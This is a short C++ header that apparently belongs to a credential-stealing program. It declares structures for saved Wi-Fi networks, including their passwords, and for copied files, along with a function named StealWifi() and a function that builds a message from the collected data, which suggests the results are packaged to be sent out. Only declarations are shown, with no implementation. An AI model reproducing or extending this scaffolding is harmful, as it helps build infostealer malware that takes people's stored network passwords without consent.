#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct WifiNet {
    std::string ssid;
    std::string auth;
    std::string cipher;
    std::string password;
};

struct WifiFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct WifiOut {
    bool found = false;
    long nnets = 0;
    long nfiles = 0;
    std::vector<WifiNet> nets;
    std::vector<WifiFile> files;
    std::string summary;
};

WifiOut StealWifi();
std::string BuildWifiMsg(const WifiOut& w);
